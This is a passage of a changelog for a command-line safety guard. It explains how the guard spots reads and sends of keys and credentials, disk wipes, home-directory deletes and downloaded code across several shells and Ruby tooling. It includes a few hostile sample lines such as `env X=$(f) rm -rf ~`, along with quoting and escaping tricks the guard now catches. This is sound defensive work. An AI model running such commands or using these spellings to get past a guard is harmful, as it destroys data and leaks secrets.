  makes the line `unknown`. A name only partly known in
  a folder that holds keys or credentials is a read of that folder, as a name
  wholly unknown is.
- `milo-guards-shell`: a key's file below a folder only known when it runs is
  read as a key in the home directory, which that folder may be, or a folder
  that holds it or sits below it, in a read, a send (a value of a curl option
  that reads a file included, with the option's letters attached to its value
  as curl reads them) and the folder a `cd` to one leads to, which is a
  folder only known when it runs. A name that is no key there is no finding,
  and nor is the file an option of another program than curl names with it
  attached to the option: such a word is not read as a file of its own
  (curl's attached options are read with their option). An operand with a name
  before the variable is read as its program reads it: a program that opens the
  file after the name and `=` reads it there, and, in a POSIX line, one that
  reads a file from the operand's mark (`name=@file`, `name@file`) keeps its
  name and mark when the variable follows them, so it sees its mark.
  `//` before such a key is a folder of the root in a POSIX line, a share of a
  server only when the line runs on Windows.
- `milo-guards-shell`: a value the line gives a variable is that value where a
  command, a redirect's file or a `cd` expands the variable: the command is
  read again with each value the line gives it, a key's path among them is a
  read or a send of the key, and the command as written is read as before. A
  value with blanks is the words the shell makes of it, and one of more than
  sixteen words that a command expands outside quotes is not read: the word is
  read with fewer values than the line gives. Inside quotes the value is one
  word, however many words it holds. What a line may make of them is counted in the words the readings
  come to, after the values are split, and in the bytes they copy: a long
  value that a line uses many times makes the line `unknown`. The reason of a finding from the
  folder a `cd` to a variable's value leads to, a write among them, does not
  say that a `cd` failed. A command that changes
  the line or a variable is read as written only. A word read with fewer
  values than the line gives, and a line that makes more readings than the
  guard makes, are `unknown`.

## 0.3.5 (2026-11-29)

A patch release with security fixes. What the guards answer changes, and what
a caller compiles against does not: the values a line sets for a variable a
later program reads are kept through wrappers, `eval`, cmd's `call set`,
PowerShell's ways of setting one and the table of `Start-Process`, and every
value the line may give is judged; an append is joined to each value the line
gave, and an append to a value the line did not surely set, or to a command
line, is `unknown`; `read`, `mapfile`, `readarray` and `printf -v` set the
variables they name; a function put in the environment for a bash is read as
code; a version manager's variable that points outside the workspace is
`unknown`; and a value is surely set only when nothing may stop it, which a
declaration bash rejects and a redirect that may fail can. A few answers became
`safe` on purpose: an assignment the line surely makes replaces an earlier
value, and a version manager's own default home is no folder outside the
workspace. Of the 2,934 everyday answers, 2,908 are `safe`, as in 0.3.4: a
false-alarm share of 0.9 % (0.3 % in a POSIX shell, none in PowerShell, 4.6 %
in cmd), and no everyday answer moved.

- `milo-guards-shell`: a value a line sets for a variable a later program
  reads is no longer lost or hidden. A declaration behind an assignment or a
  builtin (`export` or the like with a prefix assignment, or behind `command`),
  what a script run in this shell sets (`eval`, PowerShell's `Invoke-Expression`)
  and cmd's `call set` set the variable for the commands after them, as the
  line's own declaration does. A command a variable names for `npx` and `npm
  exec`, and the options `zip` reads, are read for every value the line may
  give: one given in a branch, a subshell, a function body or after `&&` or
  `||` no longer hides the one before it, and only a value the line surely
  gives takes the place of the ones before it. A value the line gives only
  where it may not run is one more the variable may hold, besides what the
  environment gave it: `zip` may read `ZIP` when `ZIPOPT` is only set there.
  A declaration that may fail sets nothing the line can count on: `local`
  outside a function, `export`, `declare`, `typeset` or `readonly` given an
  option the guard does not know, or a group or a command with a redirect
  other than a close (`>&-`), a here-document, a here-string or a file
  redirect to `/dev/null`: any other file, a word only known when it runs and
  every copy of a descriptor (`>&2`, `2>&1`, `<&3`) may fail.
  cmd's `call` is read through each `call` in front of it and its carets, and
  an unquoted `set` ends its value at `&` and `&&` and runs what follows in
  the same cmd, as the quoted one does.
- `milo-guards-shell`: a value appended to a variable a program reads as
  arguments or as a command (`NAME+=…`) is joined to each value the line gave
  that variable since the line last surely gave it one, so the arguments or
  the command the two make are the ones read, not the appended text alone. An append to a variable the line did not
  surely give a value (its values are in a branch, a subshell, a function body,
  after `||` or a command's own) is also the appended text alone. A value an
  append makes past 256 bytes is only known when it runs, so a line of many
  appends is read in time that grows with its length. An append to a
  command a variable names that the line did not give in full adds arguments to
  a command the guard cannot read, and is `unknown`.
- `milo-guards-shell`: fish's `builtin set` sets a variable as `set` does, as
  `builtin export` and `command export` set one in a POSIX shell.
- `milo-guards-shell`: a variable a program reads that `read`, `mapfile` or
  `printf -v` sets is the value they give it (what `printf` prints, where
  that is known) or one only known when it runs, as it is for an `export`
  of it. `printf` sets a variable only as bash reads its options: `-v NAME`
  or `-vNAME` before the format (a word that starts with `-` before it is an
  invalid option, and sets nothing), and the element of an array is not the
  variable. A word before the format that is only known when it runs may be
  `-v`: the line is `unknown` ("sets a variable only known when it runs")
  when a name and a format come after it and the name is only known when it
  runs or is a variable a program reads. What it prints is not built past the
  longest line. `builtin` takes a `--` before the name it runs. cmd reads Git for Windows' `env` as the
  wrapper it is, and the variables in the table of PowerShell's `Start-Process
  -Environment` are read as the started program's own: `NODE_OPTIONS` among
  them is judged for node, a runner that starts it, a shell (`cmd`,
  `powershell`, `pwsh`, `bash`, `sh` and the like) or a wrapper that starts
  programs (`env`, `wsl`, `timeout`, `xargs` and the like), or a program only
  known when it runs.
- `milo-guards-shell`: a function a line puts in the environment for a bash to
  import (a `BASH_FUNC_` variable, or the macOS bash 3.2's `__BASH_FUNC<…>()`,
  set by PowerShell and cmd too) is read as the definition it is, and one
  that cannot be read is `unknown`. The variables the version managers read to
  pick a program and where to look for it (`rbenv`, `pyenv`, `nodenv`,
  `goenv`, `asdf`, `mise`, `sdkman` and `nvm`) are read as the variables Ruby
  loads code through are: a folder outside the workspace, or a value only
  known when the line runs, is `unknown`. The folder each manager is in
  without its variable is not outside the workspace, and the folders of `nvm`
  and `sdkman` are judged for the scripts a line sources and for the shell
  functions `nvm` and `sdk` that run what the folder holds (`NVM_DIR` for
  `nvm`, `SDKMAN_DIR` and `SDKMAN_CANDIDATES_DIR` for `sdk`), not for every
  program.

## 0.3.4 (2026-11-29)

A patch release with security fixes. What the guards answer changes, and what
a caller compiles against does not: an administrative drive share on any
server is judged as the drive it serves, as the guard cannot know this
machine's name; a device or long path written in a POSIX line on Windows is
read as Windows opens it, so a raw disk is judged as one; and another user's
home folder named with a tilde is judged where a system keeps it. A few
answers became `safe` on purpose: a quoted or escaped tilde is a name in the
working folder, the caller's own home spelled with its name is that home, and
reserved device names in a POSIX line on Windows are no file. Of the 2,934
everyday answers, 2,908 are `safe`, as in 0.3.3: a false-alarm share of 0.9 %
(0.3 % in a POSIX shell, none in PowerShell, 4.6 % in cmd), and no everyday
answer moved.

- `milo-guards-core`, `milo-guards-shell`, `milo-guards-file`,
  `milo-guards-script`: an administrative share of a drive or of the Windows
  folder is read as that disk on any server, not only on the names every
  machine gives itself: the guard cannot know this machine's own name, so the
  path after the share is judged as that drive's path, a key or a credential
  on it is read as one, and a system folder on it is one. In cmd, PowerShell
  and a POSIX shell on Windows the same holds when the server is only known
  when the line runs (an environment variable or a command). A share that is
  not a disk's stays a share. A path spelled from such a share is still a
  share whatever the disk holds there, so `milo-guards-file` reports
  `network_share` for it even where the disk's path is the workspace's, and a
  write to it is also `write_outside`; a caller whose own workspace is on an
  administrative share keeps that share as it spelled it, and the paths of the
  workspace through it are its own.
- `milo-guards-shell`: in a POSIX shell on Windows, a path in the device
  namespace or a long path (a disk, a volume, a drive itself, or a share), in
  either kind of separator, is read as Windows opens it, so a write over a
  disk by any such spelling is `wipe_disk`, as it is in PowerShell and cmd; a
  read of one is `read_secret`; the null device in that namespace is the null
  device.
- `milo-guards-shell`, `milo-guards-script`: in a POSIX shell, and in the
  code a script guard reads, another user's home directory (`~user`) is read
  as the folders a system keeps it in, not as a place only known when it runs:
  a script a shell or an interpreter runs from under it is `unknown` for
  running a script outside the workspace, as one under a spelled-out home is,
  and a delete, a write, a permission change or an unpack there is judged as
  beyond the workspace, or as the key, the startup file or the home directory
  it is in one of those folders. A read of one of its files that is no key is
  `safe`, as one beyond the workspace is; the shell guard's `effect` of a line
  that only reads it is still `unknown`, since it cannot name the path. Of
  the folders a home may be in, the most serious is where it lands. The
  caller's own home directory spelled with its name is the home directory.
  A `~` that is quoted or escaped before a name is a name in the working
  folder, no one's home. An output of `dd` in another user's home may be a
  disk, so it is `wipe_disk` as one only known when it runs is. A word that
  starts with a directory stack entry (`~-`, `~+2`) is a folder only known
  when it runs that may be the home directory, so a key or a credential under
  it is read as one.

## 0.3.3 (2026-11-28)

A patch release with security fixes. What the shell guard answers changes,
and what a caller compiles against does not: `flock`'s options are read as
flock reads them; the files `curl` and `wget` write besides the download are
judged as writes, every spelling of their options is read as the program
reads it, and a file they send or read that is only known when the line runs
is `unknown`; a container run that mounts the machine's folders beyond the
workspace, or folders only known when it runs, is flagged; the configuration,
log and host-key files of `ssh` and its relatives are read; a subcommand of a
package runner that is only known when it runs is `unknown`; and a Windows
path with an alternate data stream is judged where its file lands. A few
stream paths of workspace files that were `unknown` are now `safe`. Of the
2,934 everyday answers, 2,908 are `safe`, as in 0.3.2: a false-alarm share of
0.9 % (0.3 % in a POSIX shell, none in PowerShell, 4.6 % in cmd), and no
everyday answer moved.

- `milo-guards-core`, `milo-guards-shell`: a Windows path that ends in a
  stream of a file or a folder is judged where the path before the stream
  lands, as a stream of a file is that file to read, write or run and one of a
  folder is in that folder; it was a place only known when it runs. A
  PowerShell word of a variable, a colon and a name given to a program that is
  not a cmdlet is one word, and a home directory written with a colon after it
  is the home directory in a line of any shell. A wildcard before the first
  colon may be a pattern of a PowerShell drive's name, not a stream of a file:
  that path stays only known when it runs.
- `milo-guards-shell`: a container that mounts a path of the machine (the
  volume and mount options of `docker`, `podman` and `nerdctl`, for `run`,
  `create` and compose's `run`) runs a command on those files that the line
  does not show. A mount of a path beyond the workspace, or only known when it
  runs, is `unreadable`; the workspace, a plainly named folder in a temporary
  one and a volume that is not a path of the machine are not mounts of it, and
  a temporary folder itself, the folders of the display, terminal and agents
  in it, and a working directory the line sets or a `pwd` it redefines are.
  The options are read as the container's program reads them, up to the image,
  and `--mount` as docker reads it. A configuration file given to OpenSSH's
  programs, or read by an `Include` setting, is a file the guard does not
  read, and `unknown`; the log and the known hosts files they write are judged
  where they land, and a setting only known when it runs may be either. A
  mount whose field besides the source holds an expansion, or a quote or an
  escape that the shell takes out (the field may then be a second source, and
  docker takes the last), a flag of the run that takes no value (including the
  global ones podman and nerdctl accept after `run` too), one that may take a
  value or not, the Docker socket and a root file system a container is given
  are read as the mount they are. An option written as one word with an
  expansion in quotes in it is read by its name and the value written with it,
  which is only known when the line runs, and the options after it are read
  on, so a volume option after it is still a mount; a `--mount` value written
  after an equals sign is read as one after a space is. A word that starts as
  an option and is not read as one may be any, and is a path only known when it
  runs. A subcommand of `cargo`, `npm`, `pnpm`, `yarn`, `uv`, `pipx` or one of
  the runners of a project's environment (`poetry`, `pdm`, `hatch`, `conda`,
  `pixi`, `pipenv`, `volta`) only known when it runs is `unknown`.
- `milo-guards-shell`: the files `curl` and `wget` write besides the download
  are judged where they land, as a download's file is: the logs, the cookies,
  the traces, the saved headers and the state they keep between runs. Every
  spelling of the options of the two programs is read as the program reads
  it: a value after the option's name, attached to it, or at the end of a
  cluster, and a long option written as a start of its name that no other
  option of the program shares. A format or a value that holds an expansion
  may name any file, so it is a write to a file only known when the line runs,
  and a format read from a file is `unknown`, as a configuration file is. The
  `--expand-` options of curl are read as the options they expand. A file that
  either program sends or reads, and that is only known when the line runs, is
  `unknown` in every spelling: in any option that names a file to send, in
  a form field, a header, an upload, a variable of curl's own, quoted or not,
  with the value attached to the option or apart from it. A file written out
  beside an expansion is the file it names, and one whose own name holds an
  expansion is only known when it runs. The words of a function's parameters
  and of a loop over words written out are read where they are given. A secret
  that a file named for sending holds stays a secret sent.
- `milo-guards-shell`: `flock` reads its options as it does. A `-c`
  (`--command`, or a prefix of it) among its own options, or straight after
  the lock file, hands a line to a shell; a `-c` in the words of the command
  after the lock file is that command's own, so the program is judged with
  its own words. A word only known when it runs where the lock file would
  stand may be options, so each reading is judged.

## 0.3.2 (2026-11-28)

A patch release with security fixes. What the shell guard answers changes,
and what a caller compiles against does not: the commands fish is given are
read the way fish reads them, a line that was judged less serious than what it
does is judged as what it does, and more lines are `unknown`. A variable
assignment whose value is only known when it runs no longer hides the command
after it (also after `time`, `!` and `env`, in any shell), and a word written
like an assignment that the shell runs as a program is read as the program.
Of the 2,934 everyday answers, 2,908 are `safe`, as in 0.3.0: a false-alarm
share of 0.9 % (0.3 % in a POSIX shell, none in PowerShell, 4.6 % in cmd), and
no everyday answer moved.

- `milo-guards-shell`: the commands fish is given (`fish -c`, `-C` and
  `--init-command`) are read the way fish reads them, not as POSIX does. An
  escape outside quotes that makes a letter, a digit or one of a few path
  characters is that character, so the program and the paths are the ones
  fish runs; `\'` and `\\` in a single quote are a quote and a backslash,
  so a quote ends where fish ends it; `(…)` is a command substitution, as
  `$(…)` is, with fish's own code in it; `>|` is a pipe, so the command after
  it runs and gets the output; and `>?` is a write and
  `<?` a read. `begin`, `and`, `or` and `not` given a command run it, after
  the variables they may be given first, which are the command's own;
  `eval` reads its words as fish does, and so does the action of a `trap`
  and the body of an `alias`, given as `NAME=BODY` or as fish's `NAME BODY`;
  and `begin;` with the `end` that closes it is one group, so a pipe into or
  out of it is a pipe into or out of the group. What the guard cannot spell
  exactly (any other escape, a backtick, a quote or a substitution that is
  not closed, an `&` in a word
  before a character of the word, which fish before 3.4 reads as ending the
  command, the other forms of a pipe) is `unknown`, `holds fish syntax the
  guard does not read`, with the rest of the commands judged as before. `source` and `.` in fish's
  commands read their input when they are given no file (or `-`, after `--`
  or not), and a command whose output goes through `psub` is read as a
  process substitution when it stands among commands and `psub` is given
  nothing but its plain options, so what they run from a download is
  `run_downloaded`, and from other input `run_input`, as for `bash`; a
  `psub` in a double quote, or given arguments or a redirect, is `unknown`
  and what it holds is judged besides.
- `milo-guards-shell`: a variable assignment given to `time`, `!`, `begin`,
  `and`, `or` or `not` before a command is the command's own whatever its
  value is, one only known when it runs (a substitution, a variable) too, so
  the command after it is read and judged, where it was taken for the
  program. The line is `unknown` for such a variable besides, which may be
  one the command reads. A fish `begin` or `end` that is quoted or escaped,
  and a `begin` followed by a comment or a line continuation, are `unknown`,
  as fish reads them as the keyword and the block cannot be told.
- `milo-guards-shell`: a word whose name is quoted or escaped (`'X'=v`,
  `"X"=v`, `X\=v`) is no assignment to `time`, `coproc`, `repeat`, `begin`, `and`, `or`
  or `not`, as the shell and fish read it, however many of them come before it
  (`not not 'X'=…`, `time ! time 'X'=…`, `coproc NAME { 'X'=…; }`): it is the
  program, a path judged where it lands and a name that is no path
  (`time 'X'=1 cmd`) `unknown`, where it was stepped over and the word after it
  read as the program. `time`, `!` and `not` run by `command`, `env`, `nohup` or
  `sudo` (`command time X=… cmd`) are programs and take no assignments: the
  first word is the program, `unknown` when it is a name that reads as one.
  `env` steps over an assignment whose value is only known
  when it runs (`env X=$(f) rm -rf ~`, `env PATH=$PATH:/x make`) as it does
  one it knows, so the command after it is read and judged, and the line is
  `unknown` for the variable. A program that runs `time`, `!` or `not` as a
  program (`timeout`, `xargs`, `stdbuf`, `flock`, `taskset`, `strace`,
  `chroot`, `unbuffer`, `watch`, `find -exec`, and any other) is a wrapper
  in front of a program of that name, which steps over no assignment: only
  the words of the shell itself step over them after one another. In fish's
  commands a word is an assignment only as fish takes it, a name of letters,
  digits and `_` directly followed by `=`: `NAME+=v` and `NAME[i]=v` are the
  program, and so is a word whose name holds an escape (`\x58=v`). A command
  of `watch` that starts with `time` is read both as the shell's word and as
  the program, as `sh -c` may be either.

## 0.3.1 (2026-11-28)

A patch release with security fixes. What the shell guard answers for cmd
changes, and what a caller compiles against does not: a cmd line is read as
cmd's first phase leaves it, a word that a caret and a line break run across
is read as cmd joins it, and a line cmd may read two ways is `unknown`. Some
answers are more serious than 0.3.0's: a line that was `safe` may now be a
finding of its own or `unknown`. Of the 2,934 everyday answers, 2,908 are
`safe`, as in 0.3.0: a false-alarm share of 0.9 % (0.3 % in a POSIX shell,
none in PowerShell, 4.6 % in cmd), and no everyday answer moved.

- `milo-guards-shell`: a cmd line is read as cmd's first phase leaves it, the
  one that puts in the value of each `%name%` before the quotes, carets and
  operators are read. A `%` that closes a name no variable has, or a name
  with white space in it, stays in the text and starts the next pair; a caret
  before a part of a value that is nothing, of a variable cmd defines itself
  (`CD`, `DATE`, `TIME`, `RANDOM`, `ERRORLEVEL`, `CMDEXTVERSION`,
  `HIGHESTNUMANODENUMBER`, and only with command extensions on), escapes the
  character after it, as the quote that follows it. An ordinary variable may
  not be defined, so a part of its value may be nothing and is not known to
  be, and a start number cmd may read another way (a sign, a zero before it)
  is not known to leave nothing. A line that one reading of a `%…%` finds a
  quote, a caret or an operator in and another does not is `unknown`, and
  still read: a name or a replacement that holds one, the line cmd was
  started with, a name that may start a pair where another closed one, and a
  caret before one or more parts of a value that may be nothing when one
  follows them. Only the value of a `set` was read so; every command is now.
  A line does not say whether the cmd it runs in has command extensions off
  (the registry sets them), so a caret before a part that is nothing of a
  variable cmd defines itself, then a quote, a caret, an operator or a line
  break, is read both ways, also after `/e:on`: the line is `unknown`, and
  what each reading finds is found.
  The text of a `call`, an `if` or a `for` the guard reads again on its own,
  and of a comment with `'VBS`, is read so too, where it was read as written.
- `milo-guards-shell`: a caret and a line break inside a word of a cmd line
  join the lines, so the word goes on: a command, a program's path, or an
  argument spelled over two lines is read as the one word cmd runs, where it
  was read as two. A caret and a line break followed by white space or by
  another line break after a command's first word are `unknown`: how cmd
  reads the escaped character is not known. A label, a `::` comment or a
  `rem` that a caret and a line break join to the next line is `unknown`,
  and the text after the break is read as a command, as it was before the
  lines were joined, as cmd's first phase reads it (a quote a caret escapes
  is a character, a `%…%` is put in); a `rem` is one however cmd takes it for
  the command (a delimiter after it, an `@`, any case, a caret in its name).
  So is a line the grammar cannot read once the lines are joined, which is
  also read with the lines apart.

## 0.3.0 (2026-11-28)

A minor release: Ruby is read (#305). The code reader reads it, the shell
guard reads `ruby -e` and Ruby handed to `ruby` or `irb` on its input, and
the script guard judges it; Ruby given inline was `unknown` until now. What a
caller compiles against grows: `Language` has a new variant, `Ruby`, which
breaks a caller's exhaustive `match` on it, and the code reader has a new
function, `refusal`. A new dependency comes with it, tree-sitter-ruby 0.23,
behind a `ruby` feature that is on by default. Some answers are more serious
than 0.2.2's: a line that runs Ruby, one of the tools around it (`ruby`,
`irb`, `rake`, `rails`, `bundle`, `gem` and the version managers) or a
variable they read, inline Python and JavaScript in a loop, a function or a
trap, a variable exported under a quoted or escaped name with an append
(`+=`), and a variable csh, tcsh or fish exports, is judged by what it does,
and one that was `safe` may now be `unknown` or a finding of its own. Of the
2,934 everyday answers, 2,908 are `safe`, as in 0.2.2: a false-alarm share of
0.9 % (0.3 % in a POSIX shell, none in PowerShell, 4.6 % in cmd), and no
everyday answer moved.

- `milo-guards-shell`: the name an `export`, a `declare` or the like is given
  with an append (`NAME+=value`), quoted or escaped, is the name before the
  `+`, as it is when written bare, so every rule that reads the variable (a
  program's options, its proxy, its pager, the command it runs to reach a
  remote, the options of node, python and zip, the file a shell runs first)
  finds it; an append to `NODE_OPTIONS` adds to the value the line gave it.
  An append to a variable that holds one path (a Gemfile, a settings file, a
  folder Ruby's tools read, the file a shell runs first), to a value the line
  did not set, joins what the variable already holds, so what the path is
  is only known when it runs: `unknown`, written bare, quoted or escaped.
- `milo-guards-shell`: csh's and tcsh's `setenv`, and fish's `set`, in the
  commands those shells are given, export the variable as `export` does, with
  the same rules and notes: the programs after it get the variable, a name
  only known when it runs is `unknown`, and so is a value of more than one
  word. A fish `set` that gives a variable a value does so whether or not it
  says `--export` or `-x` (also among other flags in a cluster), as it keeps
  the export status of a variable the shell inherited; `-a` and `-p`
  (`--append`, `--prepend`) are appends. The forms that export nothing are
  `-u` (`--unexport`), and those that erase (`-e`), query (`-q`), name (`-n`),
  show (`-S`) or give help (`-h`) on a variable; `-L` (`--long`) only changes
  how one is listed.
- `milo_guards_code::Language::Ruby`, read with tree-sitter-ruby behind the
  reader's `ruby` feature, on by default; the shell guard's and the script
  guard's `ruby` features, on by default, turn it on. Without it the variant
  is still there and no Ruby is read: `unknown`.
- `read` finds Ruby's deletes, writes, reads, moves, links, permissions,
  programs and command lines (`system`, `exec`, `spawn`, backticks,
  `IO.popen`, `Open3`, `Kernel#open("|…")`), kills, `Dir.chdir` and writes to
  `ENV`; `eval` of a literal is read again, of code fetched from the network
  is `run_downloaded`, and `require`, `load` and the calls that call a
  method by a name are code not read. `understand` holds Ruby to a strict
  subset of its own (`docs/design/code.md`).
- Ruby is held to what Python and JavaScript are held to in 0.2.0: code of
  at most 3 KiB (`MAX_LEN`; longer Ruby is `unreadable` to the script guard
  and `unknown` to the shell guard), one budget of work for every reading of
  a call, a line or a piece of code, and no Ruby read through a syntax
  error. Before it is parsed, the raw text is held to what
  tree-sitter-ruby's scanner can keep (a heredoc's word, the `#{` and the
  heredocs of the whole text, a `%` literal's nesting), wherever they stand:
  code past one is `unreadable` or `unknown`, not read, where the grammar
  would otherwise have aborted the process. An embedded document the
  grammar ends at a line Ruby does not (`=endx`, `  =end`, `*=end`) is code
  not read, where the code after it is a string to the grammar and Ruby's
  to run; a first line `#!` with switches, or without `ruby`, is not
  understood and not read whole, as Ruby applies it when it runs a file; a
  backslash before a line's end in a string is dropped as Ruby drops it. A
  `\c`, `\C-` or `\M-` takes the next character in Ruby, a quote too, and
  two in the grammar: such an escape is not understood, and the text with
  one that is not followed by a letter or a digit is not read.
- `ruby`, `jruby` and `truffleruby` read their code whole only in the
  workspace's folder (JRuby reads `.jrubyrc` and `.jruby.java_opts` there,
  and `ruby` may be JRuby), `mruby` and `mirb` are interpreters whose code
  is `unknown`, and a project a runner sets up from where the line runs is
  judged like one from a file outside (every `bundle` subcommand but
  `version`, `help`, `config` and `init`, and `uv run`): one run from a
  folder outside the workspace, or given a Gemfile outside it, is `unknown`.
- rake's options are read as OptionParser reads them: a short option in a
  cluster, and any start of a long option's name that only it has, are read
  as the option they are, an option the guard cannot place is `unknown`,
  and so are `rake -r` and `RAKEOPT`. `rubyw`, `ruby-3.3` and `jirb` are
  read as `ruby` and `irb`; `rvm VERSION do`, `chruby-exec VERSION --` and
  `asdf exec` are runners as `rbenv exec` is; `rails runner`, `rails
  console` and `pry` run code the guard does not read. `RUBYOPT`, `RUBYLIB`,
  `GEM_HOME`, `GEM_PATH`, `BUNDLE_PATH`, `BUNDLE_APP_CONFIG` and
  `BUNDLE_SETTINGS` set on a line in front of a Ruby tool are `unknown`, as
  is `ruby -r PATH` outside the workspace, `bundle config --global`,
  `bundle plugin install` and `bundle init --gemspec` outside it.
- A word `bundle exec` is given that holds white space or shell characters
  is judged as the shell line it is, `ruby -S NAME` as `NAME`, and `rails` hands
  what is not its own command to rake, whose options (`-e`, `-f`, `-C`, `-R`,
  `-I`, `-r`) are judged where they stand; the Ruby loader variables are
  judged for any program, by the paths they name; `bundle config` written
  without `--local`, `asdf plugin add`, `gem install -g FILE`, `gem build`,
  and `rails new -m` are judged as downloaded or outside code; `asdf env`,
  `rvm-exec`, `rvm-shell`, `rvm-auto-ruby` and `rvm VERSION ruby` are read;
  a library or load path given as `~`, a drive or a share is judged as the
  path it is, for `irb`, `erb` and `pry` too.
- `milo_guards_code::refusal(language, code)` says, in words, why the reader
  refuses code before it parses it (a Ruby heredoc word, an embedded document
  or an escape the grammar reads otherwise than Ruby, more than the grammar's
  scanner holds); the script guard gives it as the reason of `unreadable`.
  Ruby's switches that take digits or a character (`-W0`, `-0777`, `-T3`,
  `-Ku`) leave the letters after them in the word to be read (`-We` is `-W`
  and `-e`); `ruby -S` is judged as the program it names only when its other
  options load or move nothing, `-I` takes a list of folders, a path only
  known when it runs is `unknown` where a library or a file of rake is
  loaded, `RUBYOPT` is read as the switches it holds, `bundle console` reads
  its input, and the commands of `bundle` and `gem` are read by the start of
  their name that only they have.
- `ruby -S PATH`, `ruby -C DIR` and `-X`/`-x` are judged by where the file or
  folder is. `-X` is a folder to move to for `ruby`; for `jruby` it is an
  option of its own that takes the rest of its word, and one with no name is
  not placed (`unknown`); for `truffleruby` no `-X` is placed, and the folder
  it runs in is `unknown`. `gem install -g` and `gem build -C` are read as
  their parsers read them, and `-I` lists split at `;` on a Windows machine.
- `ruby -e` code that only computes or prints is `safe`, and code that
  deletes the home directory is `delete`; `-r`, `-I`, `-x`, `-S`, an encoding
  option, `RUBYOPT` and any Ruby not read whole stay `unknown`. `irb` and
  `erb` reading their input are interpreters that read it (`erb x.erb` is a
  file of the workspace's own), and `bundle exec CMD` (`bundler`, `bundle _2.4.0_
  exec`), `rbenv exec CMD` and `gem exec PROGRAM` are runners that judge
  what they run. `rake -e CODE` is read as Ruby; `ruby3.3`, `jruby` and
  `truffleruby` are read as `ruby` is. A project a runner sets up from a
  file outside the workspace (`bundle exec --gemfile`, `BUNDLE_GEMFILE`,
  `uv run --project`, `uv --directory`) is `unknown`: the runner runs that
  file's code.
- A Ruby that requires `bundler` (`-rbundler/setup`, `--require`, or in
  `RUBYOPT`; any case, the name's `.` and `..` resolved as Ruby expands a
  path, one that still holds `..` or a short name of Windows taken for it)
  evaluates
  the Gemfile `BUNDLE_GEMFILE` or `RUBYGEMS_GEMDEPS` names (`-`: the one found
  from the folder Ruby runs in), or the one in the folder the line runs in
  after every `-C` and `-X` has moved it, and is judged as a project there;
  a relative `-r`, `-I` and Gemfile are from that folder. `BUNDLE_GEMFILE` is
  judged for every program. A folder a Ruby tool is handed (load paths, `-C`, `-X`,
  `-x`, rake's `-R`, `-I` and `-C`, `GEM_HOME`, `GEM_PATH`, `BUNDLE_PATH`)
  must be in the workspace or the workspace itself: a folder that holds the
  workspace (`..`) is `unknown`. `rake -R` and `RAKELIBDIR` are lists split
  at the path separator, `gem -C DIR` moves first, `gem` reads a
  `--config-file FILE` anywhere among its arguments (also `gem3.3`) as
  `GEMRC` is, each `-C` and `-X` of a Ruby is judged from where the one
  before it landed and its script from where the last did, a line of more
  libraries and load paths than are looked up one by one (or more than 32
  folders) is `unknown` for them, a variable given in several spellings on a
  Windows machine is judged in each, `ruby -e CODE ARGS` is read whole as
  `ruby -e CODE` is when every word of ARGS is a plain one (known, no brace
  list or wildcard that could become an option, none a dash but a leading
  `--`), a `File.read`, `readlines`, `write`, `exist?` or `file?` of code is
  read whole when it names its file by a string written whole that does not
  start with `|` and gives a read, past its path, only literals (a length, an
  offset, a separator) and a literal pair or hash of `chomp`, `encoding`,
  `external_encoding` or `binmode`; `File.read`, `readlines` and `foreach`
  with a mode that writes (`mode:`, a number, `flags:`, `open_args:`), or
  given a value that is no literal (a local, a call, a conditional, which may
  be the hash of a mode), write the file, and a path that
  starts with `|` is a program, as `IO.read`'s is; `gem-3.3`, `gem3.3` and
  `jgem` are `gem` wherever the guard knows it, any word of an `rvm` line
  known only when it runs is unread, `ruby -S -NAME` is refused, a `=begin`
  that does not start its line is code not read, `irb -v` and `pry -v` are
  safe, and the loader variables are matched without regard to case on a
  Windows shell and on a Windows machine, as written on a POSIX one.
  Inline code in a loop, a function or a trap, of Python and JavaScript too,
  is read whole only when the line sets no variable anywhere (it runs after
  what follows it: a loop's variable and an assignment in front of a call to a
  function the line defines, or defines further on, count, a zsh modifier or
  wrapper before the function too), where code outside them is judged by what
  comes before it. `JRUBY_OPTS` and `TRUFFLERUBYOPT` are read as `RUBYOPT` is
  (a `-J…` word is unknown), `LOCATION` of the environment is the template
  `rails app:template` and `rake rails:template` run, and `ruby bin/rails`,
  `ruby bin/rake`, `spring rails` and `spring rake` are read as `rails` and
  `rake` are (a word of `spring` only known when it runs is unread, a rake
  task given arguments, `app:template[x]`, is the task, and the `LOCATION` of
  the environment is read wherever they start, a task by its scope
  `rake:app:template` or `^app:template` too, and `RAKEOPT` for each of them,
  in any case on Windows); every value of `BUNDLE_GEMFILE`, `RUBYGEMS_GEMDEPS`
  and the loaders a line sets is judged, however it sets it (`… || export …`,
  a group, a function), up to 12 values, 512 bytes and 32 parts in all, and 16 parts a value (the
  words of options and the parts of a list, split at `:` or `;`, the larger
  count; the names in another case, which only a Windows machine reads, have
  limits of their own), and a line that sets more is `unknown` for them; one
  kept for the commands after it with the folder the line is in (`$PWD`,
  `~+`, `$(pwd)`, `%CD%`) is `unknown` when the line moves its folder
  anywhere (a `cd` before or after it, in a loop, a function or a script,
  `ruby -C`, `env -C`, `find -execdir`); every value `LOCATION` is given is judged, the
  riskiest counts; `time` and `repeat` in front of an assignment, and any number of
  zsh modifiers before the function, `coproc` and a `repeat` list too, and
  an assignment in front of `eval` when the line defines a function, are
  read as the call it is.
- The words a brace list makes among those after the code of `ruby -e` are
  read as 0.2.2 reads them for every program: a list that makes the code of
  a second `-e` is read as that code, and what it does is found (`delete`,
  where it deletes), and one that makes any other option stays `unknown`.
- Perl, PHP and Lua given inline are still `unknown`.

## 0.2.2 (2026-11-28)

A patch release with security fixes. What the shell guard and the core's
paths answer changes, and what a caller compiles against does not: the shell
guard reads more of what a line does, a line that was judged less serious
than what it does is judged as what it does, and more lines are `unknown` or
`unreadable` for it. Of the 2,934 everyday answers, 2,908 are `safe`, as in
0.2.1: a false-alarm share of 0.9 % (0.3 % in a POSIX shell, none in
PowerShell, 4.6 % in cmd), and no everyday answer moved.

- `milo-guards-shell`: the value of an option is read wherever the option
  stands: attached to a short option, after `=`, or taken by the last
  letter of a cluster of flags. A file a program is told to read or to
  send, and where a download lands (wget's `-P` in a cluster too), are read
  so. A letter that is a flag in some command of a program takes no word
  there, a word that starts with `-` is never passed over as another
  option's value, and a cluster of `xargs` flags ends at the options that
  take only the rest of their word, and the replace options of one take
  their string.
- `milo-guards-shell`: a copy from another machine is judged by every place
  on this machine it may land. The options of the copy tools and their
  values are not operands, a flag takes no word, and an option the guard
  does not know, which may take the next word, makes every operand on this
  machine a place it may land. An option with an optional value takes the
  next word only when it is one of the values, and one with several values
  leaves every operand a place it may land.
